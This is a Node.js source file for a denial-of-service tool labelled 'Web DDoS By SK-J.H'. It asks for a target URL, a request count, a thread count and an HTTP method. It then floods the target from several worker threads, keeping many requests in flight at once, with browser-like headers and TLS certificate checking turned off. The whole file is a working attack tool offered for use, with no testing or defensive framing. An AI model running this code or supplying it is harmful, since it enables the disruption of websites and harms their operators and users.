const http = require('http');
const https = require('https');
const { Worker, isMainThread, workerData } = require('worker_threads');
const readline = require('readline');

if (isMainThread) {
    const rl = readline.createInterface({
        input: process.stdin,
        output: process.stdout
    });

    console.log("\x1b[1;35m===================================================\x1b[0m");
    console.log("\x1b[1;31m                 Web DDoS By SK-J.H                       \x1b[0m");
    console.log("\x1b[1;35m===================================================\x1b[0m\n");

    rl.question("[?] Set Target URL: ", (targetUrl) => {
        if (!targetUrl || targetUrl.trim() === '') {
            console.log("\x1b[31m[-] URL cannot be empty.\x1b[0m");
            rl.close();
            process.exit(1);
        }

        let finalUrl = targetUrl.trim();
        if (!/^https?:\/\//i.test(finalUrl)) {
            finalUrl = 'http://' + finalUrl;
        }

        try {
            new URL(finalUrl);
        } catch (e) {
            console.log("\x1b[31m[-] Invalid URL format.\x1b[0m");
            rl.close();
            process.exit(1);
        }

        rl.question("[?] Set Total Requests: ", (reqsInput) => {
            const totalReqs = parseInt(reqsInput) || 1000;

            rl.question("[?] Set Number of Threads (CPU Cores) [Default: 4]: ", (threadsInput) => {
                const threadCount = parseInt(threadsInput) || 4;

                rl.question("[?] Set Request Method (GET / POST) [Default: GET]: ", (methodInput) => {
                    const method = (methodInput || 'GET').trim().toUpperCase();
                    rl.close();

                    startAttack(finalUrl, totalReqs, threadCount, method);
                });
            });
        });
    });

    function startAttack(targetUrl, totalReqs, threadCount, method) {
        console.log(`\n\x1b[1;31m[+] Deploying HTTP Flood across ${threadCount} Cores against ${targetUrl}...\x1b[0m\n`);

        for (let i = 0; i < threadCount; i++) {
            new Worker(__filename, {
                workerData: { 
                    targetUrl, 
                    totalReqs, 
                    method,
                    coreId: i + 1 
                }
            });
        }
    }

} else {
    const { targetUrl, totalReqs, method, coreId } = workerData;
    const parsedUrl = new URL(targetUrl);
    
    const isHttps = parsedUrl.protocol === 'https:';
    const client = isHttps ? https : http;
    const port = parsedUrl.port || (isHttps ? 443 : 80);
    
    const options = {
        hostname: parsedUrl.hostname,
        port: port,
        path: parsedUrl.pathname + parsedUrl.search,
        method: method,
        headers: {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache'
        },
        rejectUnauthorized: false
    };

    let sentCount = 0;
    let failCount = 0;
    const MAX_CONCURRENT = 20;
    let activeReqs = 0;

    console.log(`\x1b[36m[CPU Core #${coreId}] Web Worker initialized (${method}) and ready.\x1b[0m`);

    const sendRequest = () => {
        if (sentCount + failCount >= totalReqs) return;
        if (activeReqs >= MAX_CONCURRENT) return;

        activeReqs++;
        const req = client.request(options, (res) => {
            res.on('data', () => {});
            res.on('end', () => {
                sentCount++;
                console.log(`\x1b[32m[Core #${coreId}] HTTP ${res.statusCode} -> Sent Successfully\x1b[0m`);
                activeReqs--;
                setImmediate(sendRequest);
            });
        });

        req.setTimeout(5000, () => {
            req.destroy();
            failCount++;
            console.log(`\x1b[31m[Core #${coreId}] Request Failed (Timeout)\x1b[0m`);
            activeReqs--;
            setImmediate(sendRequest);
        });

        req.on('error', (err) => {
            failCount++;
            console.log(`\x1b[31m[Core #${coreId}] Request Failed (${err.code})\x1b[0m`);
            activeReqs--;
            setImmediate(sendRequest);
        });

        if (method === 'POST') {
            const payload = JSON.stringify({ data: require('crypto').randomBytes(16).toString('hex') });
            req.setHeader('Content-Type', 'application/json');
            req.setHeader('Content-Length', Buffer.byteLength(payload));
            req.write(payload);
        }

        req.end();
    };

    const checkDone = () => {
        if (sentCount + failCount >= totalReqs && activeReqs === 0) {
            console.log(`\n\x1b[32m[+] CPU Core #${coreId}: Finished! Sent: ${sentCount} | Failed: ${failCount}\x1b[0m`);
            process.exit(0);
        }
    };

    const interval = setInterval(() => {
        checkDone();
    }, 1000);

    for (let i = 0; i < MAX_CONCURRENT; i++) {
        sendRequest();
    }
}